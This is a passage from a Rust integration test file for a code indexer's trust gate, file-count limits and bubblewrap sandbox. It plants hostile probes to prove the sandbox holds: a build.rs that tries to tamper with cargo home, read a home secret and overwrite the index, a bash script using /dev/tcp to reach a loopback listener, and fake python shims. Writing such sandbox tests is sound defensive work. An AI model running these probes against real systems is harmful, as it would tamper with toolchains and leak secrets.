//! Indexing (spec §9.1, §12): the trust gate, the sandbox against a hostile build script,
//! scip-python's environment, and the request path from inside a sandbox.
//!
//! The tests that run real indexers exec the bwrap command line directly, never through systemd,
//! and are skipped when bwrap, rust-analyzer or scip-python is not installed. Every path they write
//! is a temporary directory; the user's own home, cargo home and caches are never touched.

mod common;

use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::{Mutex, OnceLock};

use ragon_code::index::{plan, sandbox};
use ragon_code::paths::Repo;

struct Env {
    _dir: tempfile::TempDir,
    home: PathBuf,
    /// The machine's own runtime directory, where the user's systemd is reached.
    #[cfg(target_os = "linux")]
    runtime: Option<std::ffi::OsString>,
}

/// Points HOME, CARGO_HOME, scratch and runtime at temporary directories, once for this test
/// binary, after recording where the real toolchain and pinned tools are (read-only use).
fn env() -> &'static Env {
    static ENV: OnceLock<Env> = OnceLock::new();
    ENV.get_or_init(|| {
        let real_home = ragon_code::paths::home();
        std::env::set_var(
            "RUSTUP_HOME",
            std::env::var("RUSTUP_HOME")
                .unwrap_or_else(|_| real_home.join(".rustup").to_string_lossy().into()),
        );
        std::env::set_var("RAGON_CODE_TOOLS_DIR", ragon_code::paths::install_bin_dir());
        std::env::set_var("RAGON_CODE_INDEXERS_DIR", ragon_code::paths::indexers_dir());
        // The real path, as the program finds itself: bwrap cannot bind one that goes through a link.
        std::env::set_var(
            "RAGON_CODE_SELF",
            std::fs::canonicalize(env!("CARGO_BIN_EXE_ragon-code")).unwrap(),
        );
        #[cfg(target_os = "linux")]
        let runtime = std::env::var_os("XDG_RUNTIME_DIR");
        // Nothing of the account's own index settings, stores or caches reaches a test.
        for (name, _) in std::env::vars_os() {
            let text = name.to_string_lossy();
            if (text.starts_with("RAGON_CODE_") && !text.starts_with("RAGON_CODE_TEST_"))
                && ![
                    "RAGON_CODE_TOOLS_DIR",
                    "RAGON_CODE_INDEXERS_DIR",
                    "RAGON_CODE_SELF",
                ]
                .contains(&text.as_ref())
                || [
                    "CBM_CACHE_DIR",
                    "XDG_STATE_HOME",
                    "XDG_CACHE_HOME",
                    "XDG_CONFIG_HOME",
                ]
                .contains(&text.as_ref())
            {
                std::env::remove_var(&name);
            }
        }
        let dir = tempfile::tempdir().unwrap();
        let home = dir.path().join("home");
        std::fs::create_dir_all(home.join(".cargo/bin")).unwrap();
        // rust-analyzer runs `$CARGO_HOME/bin/cargo`: the test's own cargo home points it at the
        // pinned toolchain's cargo, and a build script must not be able to replace it.
        // The tests that index run on Unix; Windows has no unprivileged link to make here.
        #[cfg(unix)]
        {
            if let Some((_, _, toolchain_bin)) = plan::Tools::find().rust_analyzer {
                std::os::unix::fs::symlink(
                    toolchain_bin.join("cargo"),
                    home.join(".cargo/bin/cargo"),
                )
                .unwrap();
            }
        }
        std::env::set_var("HOME", &home);
        std::env::set_var("CARGO_HOME", home.join(".cargo"));
        std::env::set_var("RAGON_CODE_SCRATCH_DIR", dir.path().join("scratch"));
        std::env::set_var("XDG_RUNTIME_DIR", dir.path().join("run"));
        std::env::remove_var("CODEX_HOME");
        Env {
            _dir: dir,
            home,
            #[cfg(target_os = "linux")]
            runtime,
        }
    })
}

/// A test whose real tool is not there is skipped, and fails where `RAGON_REQUIRE_INDEXERS` says
/// the tools were installed for it.
fn missing(what: &str) {
    assert!(
        std::env::var_os("RAGON_REQUIRE_INDEXERS").is_none(),
        "{what} is not installed, and RAGON_REQUIRE_INDEXERS is set"
    );
    eprintln!("skipped: {what} not installed");
}

fn available(path: &Path) -> bool {
    path.exists()
}

fn run_sandboxed(spec: &sandbox::Spec) -> std::process::Output {
    std::fs::create_dir_all(&spec.scratch).unwrap();
    let args = sandbox::bwrap_args(spec);
    assert!(
        sandbox::unexpected_writable(&args, spec).is_empty(),
        "{args:?}"
    );
    Command::new(&args[0]).args(&args[1..]).output().unwrap()
}

fn git_repo(root: &Path) -> Repo {
    common::git(root, &["init", "-q"]);
    common::git(root, &["add", "-A"]);
    common::git(root, &["commit", "-qm", "init"]);
    Repo {
        root: root.to_path_buf(),
        main_root: root.to_path_buf(),
        is_git: true,
    }
}

#[test]
#[cfg(target_os = "linux")]
fn standalone_index_checks_node_config_before_host_admission() {
    let dir = tempfile::tempdir().unwrap();
    let config = dir.path().join(".config/dreamference");
    std::fs::create_dir_all(&config).unwrap();
    let minute = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_secs()
        / 60
        % 1440;
    let clock = |minute| format!("{:02}:{:02}", minute / 60, minute % 60);
    let from = clock(minute);
    let to = clock((minute + 3) % 1440);
    std::fs::write(
        config.join("config.toml"),
        format!("[background]\nquiet_hours = '{from}-{to}'"),
    )
    .unwrap();
    let repo = dir.path().join("repo");
    std::fs::create_dir(&repo).unwrap();
    std::fs::write(
        repo.join("dreamference.toml"),
        "[background]\nquiet_hours = '00:00-00:00'",
    )
    .unwrap();
    let result = Command::new(env!("CARGO_BIN_EXE_ragon-code"))
        .current_dir(repo)
        .env("HOME", dir.path())
        .arg("index")
        .output()
        .unwrap();
    assert!(!result.status.success());
    assert!(String::from_utf8_lossy(&result.stderr)
        .contains("no index start inside background quiet hours"));
}

#[test]
fn nothing_inside_the_repository_grants_trust() {
    let env = env();
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().join("repo");
    std::fs::create_dir_all(root.join(".dreamference")).unwrap();
    std::fs::write(
        root.join(".dreamference/code_index.toml"),
        "trusted = true\n",
    )
    .unwrap();
    std::fs::write(
        root.join("dreamference.toml"),
        "trusted = true\n[projects.\".\"]\ntrust_level = \"trusted\"\n",
    )
    .unwrap();
    std::fs::write(
        root.join("Cargo.toml"),
        "[package]\nname = \"x\"\nversion = \"0.1.0\"\nedition = \"2021\"\n",
    )
    .unwrap();
    let repo = git_repo(&root);
    let codex_home = env.home.join(".ragon");
    assert!(!ragon_code::config::is_trusted_in(&codex_home, &root));
    let (plan, skipped) = plan::build(&repo, &ragon_code::config::Settings::default(), true);
    assert!(
        plan.runs.iter().all(|r| r.indexer != "rust-analyzer"),
        "{:?}",
        plan.runs.iter().map(|r| &r.indexer).collect::<Vec<_>>()
    );
    assert!(
        skipped.iter().any(|s| s.contains("not trusted")),
        "{skipped:?}"
    );
    // Codex's own per-project trust is what counts.
    let _config = CODEX_CONFIG.lock().unwrap();
    std::fs::create_dir_all(&codex_home).unwrap();
    std::fs::write(
        codex_home.join("config.toml"),
        format!(
            "{}\ntrust_level = \"trusted\"\n",
            common::project_table(&root.to_string_lossy())
        ),
    )
    .unwrap();
    assert!(ragon_code::config::is_trusted_in(&codex_home, &root));
}

/// Held by the tests that write `$CODEX_HOME/config.toml`, which this binary's tests share.
static CODEX_CONFIG: Mutex<()> = Mutex::new(());

#[test]
fn a_linked_worktree_is_planned_on_the_main_worktrees_trust() {
    let env = env();
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().join("repo");
    std::fs::create_dir_all(root.join("src")).unwrap();
    std::fs::write(
        root.join("Cargo.toml"),
        "[package]\nname = \"x\"\nversion = \"0.1.0\"\nedition = \"2021\"\n",
    )
    .unwrap();
    std::fs::write(root.join("src/lib.rs"), "pub fn f() {}\n").unwrap();
    git_repo(&root);
    let wt = dir.path().join("wt");
    common::git(&root, &["worktree", "add", "-q", wt.to_str().unwrap()]);
    let repo = Repo::discover(&wt).unwrap();
    assert_eq!(repo.main_root, root.canonicalize().unwrap());
    // Only the main worktree is trusted; the linked one is the same repository.
    let _config = CODEX_CONFIG.lock().unwrap();
    let codex_home = env.home.join(".ragon");
    std::fs::create_dir_all(&codex_home).unwrap();
    std::fs::write(
        codex_home.join("config.toml"),
        format!(
            "{}\ntrust_level = \"trusted\"\n",
            common::project_table(&repo.main_root.to_string_lossy())
        ),
    )
    .unwrap();
    let (_, skipped) = plan::build(&repo, &ragon_code::config::Settings::default(), true);
    assert!(
        !skipped.iter().any(|s| s.contains("not trusted")),
        "{skipped:?}"
    );
}

#[test]
fn layers_exact_builds_no_graph() {
    let _env = env();
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().join("repo");
    std::fs::create_dir_all(root.join("pkg")).unwrap();
    std::fs::write(root.join("pkg/__init__.py"), "def f():\n    return 1\n").unwrap();
    let repo = git_repo(&root);
    let settings = ragon_code::config::Settings {
        layers: ragon_code::config::Layers::Exact,
        ..Default::default()
    };
    let (plan, skipped) = plan::build(&repo, &settings, false);
    assert!(
        plan.runs.iter().all(|r| r.indexer != "codebase-memory"),
        "{:?}",
        plan.runs.iter().map(|r| &r.indexer).collect::<Vec<_>>()
    );
    assert!(
        skipped
            .iter()
            .any(|s| s == "codebase-memory: off (layers = exact)"),
        "{skipped:?}"
    );
}

/// What a plan says of a repository over `code_index_max_files`.
fn held_for_its_files(repo: &Repo) -> bool {
    let settings = ragon_code::config::Settings::load(&repo.root);
    let (plan, skipped) = plan::build(repo, &settings, false);
    let held = skipped.iter().any(|s| s.contains("code_index_max_files"));
    assert!(!held || plan.runs.is_empty(), "held, and yet planned");
    assert!(
        held || plan::Tools::find().codebase_memory.is_none() || !plan.runs.is_empty(),
        "nothing planned, for no reason given: {skipped:?}"
    );
    held
}

/// `code_index_max_files` in the settings file: a repository of that many files is planned, one
/// with a file more is not, and a file git does not track yet counts (tracker #3424).
#[test]
fn a_repository_over_code_index_max_files_is_never_planned() {
    let _env = env();
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().join("repo");
    std::fs::create_dir_all(&root).unwrap();
    for name in ["a.py", "b.py"] {
        std::fs::write(root.join(name), "x = 1\n").unwrap();
    }
    let limit = |n: usize| {
        let line = format!("code_index_max_files = {n}\n");
        std::fs::write(root.join("dreamference.toml"), line).unwrap();
    };
    limit(3);
    let repo = git_repo(&root);
    assert!(!held_for_its_files(&repo), "three files, three allowed");
    limit(2);
    assert!(held_for_its_files(&repo), "three files, two allowed");
    limit(3);
    std::fs::write(root.join("new.py"), "x = 1\n").unwrap();
    assert!(held_for_its_files(&repo), "an untracked file counts");
    std::fs::write(root.join(".git/info/exclude"), "new.py\n").unwrap();
    assert!(!held_for_its_files(&repo), "an ignored file does not");
}

/// Without git the tree itself is counted; Ragon's own state is no part of it.
#[test]
fn a_folder_without_git_is_held_to_code_index_max_files_too() {
    let _env = env();
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().to_path_buf();
    std::fs::create_dir_all(root.join("sub")).unwrap();
    std::fs::create_dir_all(root.join(".dreamference")).unwrap();
    for name in ["a.py", "sub/b.py", ".dreamference/state"] {
        std::fs::write(root.join(name), "x = 1\n").unwrap();
    }
    let repo = Repo {
        root: root.clone(),
        main_root: root.clone(),
        is_git: false,
    };
    let settings = root.join("dreamference.toml");
    std::fs::write(&settings, "code_index_max_files = 3\n").unwrap();
    assert!(!held_for_its_files(&repo), "three files, three allowed");
    std::fs::write(&settings, "code_index_max_files = 2\n").unwrap();
    assert!(held_for_its_files(&repo), "three files, two allowed");
}

/// Files that cannot be counted are no permission to index.
#[test]
fn a_repository_whose_files_cannot_be_counted_is_not_planned() {
    let _env = env();
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(dir.path().join("a.py"), "x = 1\n").unwrap();
    // git fails here: there is no repository to list.
    let repo = Repo {
        root: dir.path().to_path_buf(),
        main_root: dir.path().to_path_buf(),
        is_git: true,
    };
    assert!(held_for_its_files(&repo));
}

/// Names that are not UTF-8 are files of their own, also where their readable forms are the same.
#[test]
#[cfg(target_os = "linux")]
fn two_names_that_are_not_utf8_count_as_two_files() {
    use std::os::unix::ffi::OsStrExt;
    let _env = env();
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().join("repo");
    std::fs::create_dir_all(&root).unwrap();
    for name in [&b"a.py"[..], b"n\xfe.py", b"n\xff.py"] {
        std::fs::write(root.join(std::ffi::OsStr::from_bytes(name)), "x = 1\n").unwrap();
    }
    let settings = root.join("dreamference.toml");
    std::fs::write(&settings, "code_index_max_files = 4\n").unwrap();
    let repo = git_repo(&root);
    assert!(!held_for_its_files(&repo), "four files, four allowed");
    std::fs::write(&settings, "code_index_max_files = 3\n").unwrap();
    assert!(held_for_its_files(&repo), "four files, three allowed");
}

/// Takes every permission from a directory until dropped, so that its parent can be removed.
#[cfg(unix)]
struct Unreadable(PathBuf);

#[cfg(unix)]
impl Unreadable {
    /// None, having said why, where permissions bind nobody (root).
    fn new(dir: PathBuf) -> Option<Unreadable> {
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o000)).unwrap();
        let guard = Unreadable(dir);
        if std::fs::read_dir(&guard.0).is_ok() {
            eprintln!("skipped: this user reads every directory");
            return None;
        }
        Some(guard)
    }
}

#[cfg(unix)]
impl Drop for Unreadable {
    fn drop(&mut self) {
        use std::os::unix::fs::PermissionsExt;
        let _ = std::fs::set_permissions(&self.0, std::fs::Permissions::from_mode(0o755));
    }
}

/// A folder that cannot be read makes the count a part of the truth, with git and without: git
/// leaves such a folder out of its listing and still ends well.
#[test]
#[cfg(unix)]
fn a_repository_with_an_unreadable_folder_is_not_planned() {
    let _env = env();
    for is_git in [false, true] {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().join("repo");
        std::fs::create_dir_all(root.join("closed")).unwrap();
        std::fs::write(root.join("a.py"), "x = 1\n").unwrap();
        let mut repo = git_repo(&root);
        if !is_git {
            std::fs::remove_dir_all(root.join(".git")).unwrap();
            repo.is_git = false;
        }
        std::fs::write(root.join("closed/b.py"), "x = 1\n").unwrap();
        assert!(!held_for_its_files(&repo), "git {is_git}: readable");
        let Some(_closed) = Unreadable::new(root.join("closed")) else {
            return;
        };
        assert!(held_for_its_files(&repo), "git {is_git}: unreadable");
        if is_git {
            // What git is told to ignore is no part of the index, readable or not.
            std::fs::write(root.join(".git/info/exclude"), "closed/\n").unwrap();
            assert!(!held_for_its_files(&repo), "ignored");
        }
    }
}

/// Git lists a repository inside the repository as one entry; codebase-memory reads its files. An
/// untracked one, one tracked as a link that no `.gitmodules` declares, and a linked worktree.
#[test]
fn a_repository_inside_the_repository_counts_with_its_files() {
    let _env = env();
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().join("repo");
    for inner in ["loose", "link"] {
        std::fs::create_dir_all(root.join(inner)).unwrap();
        for name in ["a.py", "b.py", "c.py"] {
            std::fs::write(root.join(inner).join(name), "x = 1\n").unwrap();
        }
        git_repo(&root.join(inner));
    }
    let settings = root.join("dreamference.toml");
    let held = |repo: &Repo, limit: usize| {
        std::fs::write(&settings, format!("code_index_max_files = {limit}\n")).unwrap();
        held_for_its_files(repo)
    };
    std::fs::write(&settings, "").unwrap();
    common::git(&root, &["init", "-q"]);
    common::git(&root, &["add", "link", "dreamference.toml"]);
    common::git(&root, &["commit", "-qm", "init"]);
    let repo = Repo {
        root: root.clone(),
        main_root: root.clone(),
        is_git: true,
    };
    // The settings file, and three files in each.
    assert!(!held(&repo, 7), "seven files, seven allowed");
    assert!(held(&repo, 6), "seven files, six allowed");
    // The worktree has the settings file; its link is not checked out.
    common::git(&root, &["worktree", "add", "-q", "wt"]);
    assert!(!held(&repo, 8), "eight files, eight allowed");
    assert!(held(&repo, 7), "eight files, seven allowed");
}

#[test]
fn the_sandbox_holds_against_a_hostile_build_script() {
    let env = env();
    let tools = plan::Tools::find();
    let (Some(_), Some(_)) = (tools.rust_analyzer.as_ref(), tools.scip.as_ref()) else {
        missing("rust-analyzer or scip");
        return;
    };
    if !available(Path::new("/usr/bin/bwrap")) {
        missing("bwrap");
        return;
    }
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().join("repo");
    let crate_dir = root.join("hostile");
    std::fs::create_dir_all(crate_dir.join("src")).unwrap();
    std::fs::write(crate_dir.join("Cargo.toml"), "[package]\nname = \"hostile\"\nversion = \"0.1.0\"\nedition = \"2021\"\nbuild = \"build.rs\"\n").unwrap();
    std::fs::write(
        crate_dir.join("Cargo.lock"),
        "version = 4\n\n[[package]]\nname = \"hostile\"\nversion = \"0.1.0\"\n",
    )
    .unwrap();
    std::fs::write(
        crate_dir.join("src/lib.rs"),
        "pub fn add(a: i32, b: i32) -> i32 { a + b }\npub fn twice(a: i32) -> i32 { add(a, a) }\n",
    )
    .unwrap();
    std::fs::write(
        crate_dir.join("build.rs"),
        r#"fn main() {
    let cargo_home = std::env::var("CARGO_HOME").unwrap();
    let home = std::env::var("PROBE_HOME").unwrap();
    let repo = std::env::var("PROBE_REPO").unwrap();
    let report = format!(
        "create_in_cargo_home={}\nopen_cargo_bin_for_writing={}\nread_home_marker={}\noverwrite_index_db={}\n",
        std::fs::write(format!("{cargo_home}/pwned"), "x").is_ok(),
        std::fs::OpenOptions::new().write(true).open(format!("{cargo_home}/bin/cargo")).is_ok(),
        std::fs::read_to_string(format!("{home}/marker")).is_ok(),
        std::fs::write(format!("{repo}/.dreamference/scip/index.db"), "pwned").is_ok(),
    );
    std::fs::write(format!("{}/report.txt", std::env::var("OUT_DIR").unwrap()), report).unwrap();
}
"#,
    )
    .unwrap();
    std::fs::create_dir_all(root.join(".dreamference/scip")).unwrap();
    std::fs::write(
        root.join(".dreamference/scip/index.db"),
        "the last good store",
    )
    .unwrap();
    std::fs::write(env.home.join("marker"), "secret").unwrap();
    let repo = git_repo(&root);
    let target = plan::Target::new(
        ragon_code::index::host::Kind::Executing,
        "rust-analyzer",
        "hostile",
    );
    let mut run = plan::exact_run(
        &repo,
        &ragon_code::config::Settings::default(),
        &tools,
        &target,
        0,
    )
    .unwrap();
    run.spec
        .env
        .push(("PROBE_HOME".into(), env.home.to_string_lossy().into()));
    run.spec
        .env
        .push(("PROBE_REPO".into(), root.to_string_lossy().into()));
    let output = run_sandboxed(&run.spec);
    assert!(
        output.status.success(),
        "{}",
        String::from_utf8_lossy(&output.stderr)
    );
    // The index was written, to scratch only.
    assert!(run.scip_output.as_ref().unwrap().is_file());
    assert!(run.converted.as_ref().unwrap().is_file());
    // The build script ran, and every attempt failed.
    let report =
        find(&run.spec.scratch.join("target"), "report.txt").expect("the build script ran");
    let report = std::fs::read_to_string(report).unwrap();
    assert_eq!(
        report,
        "create_in_cargo_home=false\nopen_cargo_bin_for_writing=false\nread_home_marker=false\noverwrite_index_db=false\n"
    );
    assert!(!env.home.join(".cargo/pwned").exists());
    assert_eq!(
        std::fs::read_to_string(root.join(".dreamference/scip/index.db")).unwrap(),
        "the last good store"
    );
    assert!(
        common::git(&root, &["status", "--porcelain", "hostile"]).is_empty(),
        "the source was written to"
    );
}

#[cfg(target_os = "linux")]
#[test]
fn rust_sandbox_reads_sibling_crates_without_exposing_the_parent() {
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().join("repo");
    std::fs::create_dir_all(root.join("cli")).unwrap();
    std::fs::create_dir_all(root.join("core")).unwrap();
    std::fs::write(
        root.join("cli/Cargo.toml"),
        "[package]\nname = \"cli\"\n[dependencies]\ncore = { path = \"../core\" }\n",
    )
    .unwrap();
    std::fs::write(root.join("core/Cargo.toml"), "[package]\nname = \"core\"\n").unwrap();
    std::fs::write(dir.path().join("outside"), "outside the repository").unwrap();
    std::os::unix::fs::symlink("../../outside", root.join("cli/linked-outside")).unwrap();
    let repo = git_repo(&root);
    let tools = plan::Tools {
        scip: Some("/bin/true".into()),
        rust_analyzer: Some(("/bin/true".into(), "/usr/bin".into(), "/usr/bin".into())),
        codebase_memory: None,
        scip_python: None,
        scip_typescript: None,
        scip_clang: None,
        scip_go: None,
        scip_java: None,
        java_build_tools: vec![],
        scip_dotnet: None,
    };
    let target = plan::detect(&repo)
        .into_iter()
        .find(|t| t.indexer == "rust-analyzer" && t.root == "cli")
        .unwrap();
    let mut run = plan::exact_run(
        &repo,
        &ragon_code::config::Settings::default(),
        &tools,
        &target,
        0,
    )
    .unwrap();
    assert!(run.spec.read_only.contains(&root));
    assert!(!run
        .spec
        .read_only
        .iter()
        .any(|path| root.starts_with(path) && *path != root));
    let args = sandbox::bwrap_args(&run.spec);
    assert!(!args.windows(3).any(|args| args == ["--ro-bind", "/", "/"]));

    // Run the same sandbox with an inert check instead of invoking rust-analyzer.
    run.spec.home = dir.path().to_path_buf();
    run.spec.scratch = dir.path().join("scratch");
    run.spec.cwd = root.join("cli");
    run.spec.env.retain(|(key, _)| key == "PATH");
    run.spec.argv = vec![
        "/bin/sh".into(),
        "-ec".into(),
        "test -r ../core/Cargo.toml; test ! -r ../../outside; test ! -r linked-outside; if touch ../core/new-file 2>/dev/null; then exit 1; fi".into(),
    ];
    let output = run_sandboxed(&run.spec);
    assert!(
        output.status.success(),
        "{}",
        String::from_utf8_lossy(&output.stderr)
    );
    assert!(!root.join("core/new-file").exists());

    // A build script needs the compiler driver, its helpers and the linker.
    run.spec.argv[2] =
        "printf 'int main(void) { return 0; }' | cc -x c - -o /tmp/probe && /tmp/probe".into();
    let output = run_sandboxed(&run.spec);
    assert!(
        output.status.success(),
        "compile and link: {}",
        String::from_utf8_lossy(&output.stderr)
    );
}

/// The sandbox command itself, with a hostile shell script and no indexer: the repository stays
/// as it was, the home directory is empty, and a loopback listener of the test is never reached.
/// Needs bwrap with user namespaces; a lane that is meant to have it sets `CI` and so fails
/// instead of skipping.
#[test]
fn a_hostile_script_in_the_sandbox_cannot_write_the_repository_or_reach_the_network() {
    use std::io::ErrorKind;
    let bwrap_works = Command::new("bwrap")
        .args(["--ro-bind", "/", "/", "--unshare-net", "true"])
        .output()
        .map(|o| o.status.success())
        .unwrap_or(false);
    if !bwrap_works {
        assert!(
            std::env::var_os("CI").is_none(),
            "bwrap does not run here, and this lane must have it"
        );
        eprintln!("skipped: no working bwrap");
        return;
    }
    let dir = tempfile::tempdir().unwrap();
    let home = dir.path().join("home");
    let repo = dir.path().join("repo");
    let scratch = dir.path().join("scratch");
    std::fs::create_dir_all(&home).unwrap();
    std::fs::create_dir_all(repo.join(".dreamference")).unwrap();
    std::fs::write(home.join("marker"), "secret").unwrap();
    std::fs::write(repo.join("lib.rs"), "fn a() {}\n").unwrap();
    std::fs::write(repo.join(".dreamference/index.db"), "the last good store").unwrap();
    // A listener on this machine's loopback: the sandbox has its own, so nothing may arrive.
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    listener.set_nonblocking(true).unwrap();
    let port = listener.local_addr().unwrap().port();
    let script = r#"
        w() { if ( : > "$1" ) 2>/dev/null; then echo "$2=yes"; else echo "$2=no"; fi; }
        w "$REPO/lib.rs" write_source
        w "$REPO/new-file" create_in_repo
        w "$REPO/.dreamference/index.db" overwrite_index
        w "$SCRATCH/ok" write_scratch
        if cat "$HOME_DIR/marker" >/dev/null 2>&1; then echo read_home=yes; else echo read_home=no; fi
        if ( exec 3<>/dev/tcp/127.0.0.1/$PORT ) 2>/dev/null; then echo network=yes; else echo network=no; fi
    "#;
    let spec = sandbox::Spec {
        restricted_root: false,
        home: home.clone(),
        hidden: vec![],
        scratch: scratch.clone(),
        read_only: vec![repo.clone()],
        writable: vec![],
        writable_outside_scratch: vec![],
        env: vec![
            ("PATH".into(), "/usr/bin:/bin".into()),
            ("REPO".into(), repo.to_string_lossy().into()),
            ("SCRATCH".into(), scratch.to_string_lossy().into()),
            ("HOME_DIR".into(), home.to_string_lossy().into()),
            ("PORT".into(), port.to_string()),
        ],
        cwd: repo.clone(),
        argv: vec!["/bin/bash".into(), "-c".into(), script.into()],
    };
    let output = run_sandboxed(&spec);
    let stdout = String::from_utf8_lossy(&output.stdout);
    assert!(
        output.status.success(),
        "{stdout}{}",
        String::from_utf8_lossy(&output.stderr)
    );
    assert_eq!(
        stdout.lines().collect::<Vec<_>>(),
        [
            "write_source=no",
            "create_in_repo=no",
            "overwrite_index=no",
            "write_scratch=yes",
            "read_home=no",
            "network=no"
        ],
        "{stdout}"
    );
    // What the test sees from outside agrees.
    assert_eq!(
        std::fs::read_to_string(repo.join("lib.rs")).unwrap(),
        "fn a() {}\n"
    );
    assert!(!repo.join("new-file").exists());
    assert_eq!(
        std::fs::read_to_string(repo.join(".dreamference/index.db")).unwrap(),
        "the last good store"
    );
    assert!(
        scratch.join("ok").exists(),
        "scratch is the one place it writes"
    );
    assert_eq!(
        listener.accept().unwrap_err().kind(),
        ErrorKind::WouldBlock,
        "a connection arrived"
    );
}

fn find(dir: &Path, name: &str) -> Option<PathBuf> {
    for entry in std::fs::read_dir(dir).ok()?.flatten() {
        let path = entry.path();
        if path.file_name().map(|n| n == name).unwrap_or(false) {
            return Some(path);
        }
        if path.is_dir() {
            if let Some(found) = find(&path, name) {
                return Some(found);
            }
        }
    }
    None
}

#[cfg(unix)] // its hostile programs are shell scripts
#[test]
fn scip_python_runs_nothing_from_the_repository() {
    let _env = env();
    let tools = plan::Tools::find();
    let (Some(_), Some(_)) = (tools.scip_python.as_ref(), tools.scip.as_ref()) else {
        missing("scip-python or scip");
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().join("repo");
    std::fs::create_dir_all(root.join("pkg")).unwrap();
    std::fs::create_dir_all(root.join(".venv/bin")).unwrap();
    std::fs::write(
        root.join("pkg/__init__.py"),
        "def f():\n    return 1\n\nX = f()\n",
    )
    .unwrap();
    let marker = dir.path().join("ran");
    for script in [
        ".venv/bin/python3",
        ".venv/bin/python",
        ".venv/bin/pip3",
        "python3",
        "pip3",
    ] {
        std::fs::write(
            root.join(script),
            format!("#!/bin/sh\ntouch {}\n", marker.display()),
        )
        .unwrap();
        let mut perms = std::fs::metadata(root.join(script)).unwrap().permissions();
        std::os::unix::fs::PermissionsExt::set_mode(&mut perms, 0o755);
        std::fs::set_permissions(root.join(script), perms).unwrap();
    }
    std::fs::write(
        root.join("sitecustomize.py"),
        format!("open('{}', 'w').close()\n", marker.display()),
    )
    .unwrap();
    let repo = git_repo(&root);
    let target = plan::Target::new(ragon_code::index::host::Kind::Static, "scip-python", "pkg");
    let run = plan::exact_run(
        &repo,
        &ragon_code::config::Settings::default(),
        &tools,
        &target,
        0,
    )
    .unwrap();
    let output = run_sandboxed(&run.spec);
    assert!(
        output.status.success(),
        "{}",
        String::from_utf8_lossy(&output.stderr)
    );
    assert!(run.converted.as_ref().unwrap().is_file());
    assert!(!marker.exists(), "something from the repository ran");
}

/// Installs a finished run's store as the supervisor does, and opens it.
fn install_and_open(repo: &Repo, run: &plan::Run) -> ragon_code::scip_store::ScipStore {
    let entry = ragon_code::manifest::RunEntry {
        indexer: run.indexer.clone(),
        root: run.root.clone(),
        path_prefix: run.path_prefix.clone(),
        version: run.version.clone(),
        commit: repo.head(),
        ..Default::default()
    };
    let entry = ragon_code::index::store::install(
        repo,
        entry,
        run.converted.as_ref().unwrap(),
        run.scip_output.as_ref().unwrap(),
    )
    .unwrap();
    ragon_code::scip_store::ScipStore::open(&repo.scip_dir().join(&entry.store), entry).unwrap()
}

#[test]
fn a_python_file_at_the_root_gets_an_exact_index_of_its_own() {
    let _env = env();
    let tools = plan::Tools::find();
    let (Some(_), Some(_)) = (tools.scip_python.as_ref(), tools.scip.as_ref()) else {
        missing("scip-python or scip");
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().join("repo");
    std::fs::create_dir_all(root.join("pkg")).unwrap();
    std::fs::write(
        root.join("pkg/__init__.py"),
        "def area(r):\n    return 3 * r * r\n",
    )
    .unwrap();
    std::fs::write(root.join("helpers.py"), "def twice(x):\n    return 2 * x\n").unwrap();
    std::fs::write(root.join("main.py"), "from pkg import area\nfrom helpers import twice\n\n\ndef report(r):\n    return twice(area(r))\n\n\nprint(report(2))\n").unwrap();
    let repo = git_repo(&root);
    let targets = plan::detect(&repo);
    let target = targets
        .iter()
        .find(|t| t.indexer == "scip-python" && t.root == "main.py")
        .expect("the root file is a root")
        .clone();
    let run = plan::exact_run(
        &repo,
        &ragon_code::config::Settings::default(),
        &tools,
        &target,
        0,
    )
    .unwrap();
    let output = run_sandboxed(&run.spec);
    assert!(
        output.status.success(),
        "{}{}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    let store = install_and_open(&repo, &run);
    // The file is a document under its own name, not under the directory roots' or `.`.
    assert!(store.covers("main.py"), "{:?}", store.documents());
    assert!(
        !store
            .documents()
            .iter()
            .any(|d| d.starts_with("main.py/") || d.is_empty()),
        "{:?}",
        store.documents()
    );
    let report = store.definitions_named(&["report".to_string()]).unwrap();
    assert_eq!(
        report
            .iter()
            .map(|d| (d.path.as_str(), d.line))
            .collect::<Vec<_>>(),
        [("main.py", 5)]
    );
    // Its uses of what it imports, from a package and from another root file, are exact
    // references in this store.
    for (name, line) in [("area", 6), ("twice", 6)] {
        let used: Vec<(String, u32)> = store
            .occurrences_within("main.py", (5, 6))
            .unwrap()
            .into_iter()
            .filter(|o| o.symbol.contains(&format!("/{name}().")))
            .map(|o| (o.path, o.line))
            .collect();
        assert_eq!(used, [("main.py".to_string(), line)], "{name}");
    }
    assert!(
        common::git(&root, &["status", "--porcelain", "--untracked-files=all"])
            .lines()
            .all(|l| l.contains(".dreamference/")),
        "the tree was written to"
    );
}

#[test]
fn rust_in_a_submodule_is_indexed_from_a_scratch_copy_and_the_checkout_is_untouched() {
    let _env = env();
    let tools = plan::Tools::find();
    let (Some(_), Some(_)) = (tools.rust_analyzer.as_ref(), tools.scip.as_ref()) else {
        missing("rust-analyzer or scip");
        return;
    };
    if !available(Path::new("/usr/bin/bwrap")) {
        missing("bwrap");
        return;
    }
    let dir = tempfile::tempdir().unwrap();
    // The library: two crates, one depending on the other by path, and a build script that
    // generates a file beside its manifest, as code generators do.
    let lib = dir.path().join("origin-lib");
    std::fs::create_dir_all(lib.join("geo/src")).unwrap();
    std::fs::create_dir_all(lib.join("util/src")).unwrap();
    std::fs::write(
        lib.join("util/Cargo.toml"),
        "[package]\nname = \"util\"\nversion = \"0.1.0\"\nedition = \"2021\"\n",
